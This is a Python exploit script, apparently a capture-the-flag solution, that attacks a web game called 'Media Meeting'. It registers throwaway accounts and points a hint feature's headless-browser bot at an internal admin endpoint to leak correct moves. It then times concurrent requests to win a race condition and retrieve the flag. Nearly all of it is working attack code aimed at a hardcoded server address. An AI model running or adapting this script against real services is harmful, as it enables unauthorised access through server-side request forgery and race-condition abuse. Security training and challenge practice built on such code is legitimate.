"""
Media Meeting - Clean Single-Hint Oracle + Race Condition
==========================================================
Strategy:
  1. Send hint-0 at T=0       → bot-0 starts (~3s to complete)
  2. Wait 1s → play blind     → plays: 0 → 1
  3. Send hint-1 at T=1.5     → bot-1 starts (hints still TRUE, race window ~2.5s)
  4. Wait for both results    → oracle-0 (for plays=0 or 1)
                                oracle-1 (for plays=1 or 2)
  5. Play correctly with oracle

If server still crashes with 2 concurrent puppeteer:
  → Try with 1 hint, play 1 correct, then blind guess

Run with: python exploit.py [BASE_URL]
"""

import requests
import random
import string
import time
import sys
import concurrent.futures
from yarl import URL

# ============================================================
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://46.225.117.62:30001"
HINT_URL = "http://127.0.0.1:6969/api/adminPlay"
TARGET = 777
# ============================================================

def register_login(base):
    s = requests.Session()
    user = ''.join(random.choices(string.ascii_lowercase, k=10))
    pwd = "pwn123456"
    print(f"[*] Account: {user}")
    s.post(f"{base}/api/register", data={"username": user, "password": pwd})
    s.post(f"{base}/api/login",    data={"username": user, "password": pwd})
    if 'token' not in s.cookies:
        print("❌ Login failed"); return None, None
    print("✅ Logged in")
    return s, user

def get_me(s, base):
    r = s.get(f"{base}/api/me")
    return r.json() if r.ok else None

def do_play(s, base, action):
    r = s.post(f"{base}/api/play", json={"action": action})
    return r.json() if r.ok else {}

def send_hint(s, base):
    """Send 1 hint, wait for bot to return oracle. Takes ~3-4 seconds."""
    try:
        r = s.post(f"{base}/api/hint", json={"url": HINT_URL},
                   timeout=20)
        msg = r.json().get("msg", "")
        print(f"  [hint] → {msg}")
        if "CROSS" in msg.upper(): return "cross"
        if "WAIT"  in msg.upper(): return "wait"
        return None
    except Exception as e:
        print(f"  [hint] ❌ {e}")
        return None

def try_single_hint_mode(s, base):
    """
    Single hint mode: 1 puppeteer instance, safest for server.
    Gets oracle for 1 play, then plays correctly once.
    Then hints=FALSE.
    """
    me = get_me(s, base)
    print(f"\n[1-hint mode] score={me['score']}, plays=0")
    print("[*] Sending 1 hint (1 puppeteer instance)...")
    
    oracle = send_hint(s, base)
    if not oracle:
        print("❌ Hint failed")
        return False
    
    print(f"[*] Oracle: {oracle}")
    result = do_play(s, base, oracle)
    me = get_me(s, base)
    print(f"[*] Played {oracle}: {result.get('status')}, score={me['score']}")
    return True

def try_race_mode(s, base):
    """
    Race condition: send 2 hints within bot's 2.5s window.
    hint-0 at T=0, play at T=0.8, hint-1 at T=1.5
    Both see hints=TRUE (useHint fires at T≈2.5)
    """
    plays_counter = [0]  # mutable for threading
    
    print("\n[race mode] Sending 2 hints with play in between...")
    
    oracle_results = {}
    
    def hint_worker(label, delay):
        time.sleep(delay)
        result = send_hint(s, base)
        oracle_results[label] = result
        print(f"  [hint-{label}] = {result}")
    
    def play_worker(delay):
        time.sleep(delay)
        # Play cross blindly to advance plays counter
        result = do_play(s, base, "cross")
        plays_counter[0] += 1
        print(f"  [blind-play] plays≈{plays_counter[0]-1}→{plays_counter[0]}, status={result.get('status')}")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=3) as ex:
        ex.submit(hint_worker, 0, 0.0)    # hint-0 at T=0
        ex.submit(play_worker, 0.8)        # play at T=0.8 (advances plays before hint-1's bot navigates)
        ex.submit(hint_worker, 1, 1.5)    # hint-1 at T=1.5 (within race window)
    
    print(f"\n[*] Oracle results: {oracle_results}")
    
    if not any(oracle_results.values()):
        print("❌ No oracle received")
        return False
    
    # Use whatever oracle we got for the current plays count
    me = get_me(s, base)
    current_score = me['score']
    print(f"[*] After race: score={current_score}")
    
    # Play with oracle data if available
    for label, oracle in sorted(oracle_results.items()):
        if oracle:
            result = do_play(s, base, oracle)
            me = get_me(s, base)
            print(f"  [oracle play] {oracle} → {result.get('status')}, score={me['score']}")
            if me.get('flag'):
                print(f"\n🎉 FLAG: {me['flag']}")
                return True
    
    return me['score'] > current_score

def main():
    print(f"[*] Target: {BASE}")
    print(f"[*] Oracle URL: {HINT_URL}")
    
    # Step 1: Test if single hint works
    s, user = register_login(BASE)
    if not s: return
    
    me = get_me(s, BASE)
    if not me:
        print("❌ Can't reach server")
        return
    
    print(f"\n[*] Testing SINGLE HINT first (safest)...")
    print("[*] Waiting 3s for server to stabilize...")
    time.sleep(3)
    
    oracle = send_hint(s, BASE)
    
    if oracle is None:
        print("\n❌ Single hint failed. Server may crash from even 1 Chromium.")
        print("[!] Try restarting the challenge instance and running again.")
        return
    
    print(f"\n✅ Single hint WORKS! Oracle = {oracle}")
    print(f"[*] Playing correctly: {oracle}")
    
    result = do_play(s, BASE, oracle)
    me = get_me(s, BASE)
    print(f"[*] score={me['score']}")
    
    if me.get('flag'):
        print(f"\n🎉 FLAG: {me['flag']}")
        return
    
    # Step 2: hints=FALSE now. Need race condition for more oracles.
    # Create new account and try race mode
    print(f"\n[*] hints=FALSE on first account (score={me['score']})")
    print("[*] Hints=FALSE but score is building. To continue:")
    print("    The race condition is needed for more hints on same account.")
    print("    But server seems to crash with multiple Chromium instances.")
    print()
    print("[*] Alternative: run script multiple times to build score slowly?")
    print("    (each run = 1 correct play = +69 pts if cross)")
    print()
    
    # Try race on a SECOND account to test if 2 concurrent is OK
    print("[*] Testing race condition with 2 concurrent Chromium instances...")
    print("[*] Waiting 5s for previous Chromium to fully exit...")
    time.sleep(5)
    
    s2, user2 = register_login(BASE)
    if not s2: return
    
    me2 = get_me(s2, BASE)
    print(f"[*] New account score={me2['score']}, hints={me2['hints']}")
    
    success = try_race_mode(s2, BASE)
    
    me2 = get_me(s2, BASE)
    print(f"\n[*] After race: score={me2['score']}")
    if me2.get('flag'):
        print(f"\n🎉 FLAG: {me2['flag']}")

if __name__ == "__main__":
    main()